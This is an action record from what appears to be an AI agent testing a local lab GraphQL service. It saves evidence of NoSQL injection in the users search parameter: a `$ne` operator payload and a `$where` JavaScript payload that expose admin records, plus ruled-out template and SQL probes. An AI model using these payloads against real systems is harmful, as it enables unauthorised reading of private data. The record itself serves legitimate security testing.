# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体：http://127.0.0.1:5003/api/users 的 GraphQL users(search, options) 参数。动作与观测（同一入口单变量对照）：\n1) 对照：search={\"username\":\"user1\"} → HTTP 200，body 125 字节，users 仅 1 条 user1（tool_call call_20a406986abc4171a90bf5dc）。\n2) NoSQL 操作符注入：search={\"username\":{\"$ne\":null}} → HTTP 200，body 553 字节，users 返回 5 条，含 admin/admin@heytheregotrythis.com 与 admin2/admin2@goodyoutriedsomethingelse.com（tool_call 同上批次，报文 item 1361）。\n3) Mongo $where 服务端 JS 注入：search={\"__raw__\":{\"$where\":\"this.username=='admin'\"}} → HTTP 200，body 125 字节，仅返回 admin（item 1366）；另用 $where 抛错可在 400 响应中回显完整文档 JSON，证明服务端 JS 执行。\n4) 排除项：search 传 {{7*7}}、${7*7}、admin' OR 1=1-- 均返回 553 字节全量用户、无 49 回显、无 SQL 报错（item 1380/1385/1390），说明非法 JSON 被忽略而非模板/SQL 注入。\n控制含义：search 参数被 json.loads 后直接展开进 MongoEngine 查询，客户端可注入任意 Mongo 操作符与 $where JS，等价于完全控制数据库查询条件，可越过 is_admin:false 前端限制读取 admin 记录；这是越权读取 admin 的根因。","evidence_id":"inj.nosql_differential","identifier":"save_injection_differential","tool_call_id":"call_20a406986abc4171a90bf5dc","tool_name":"do_http_request"}
```

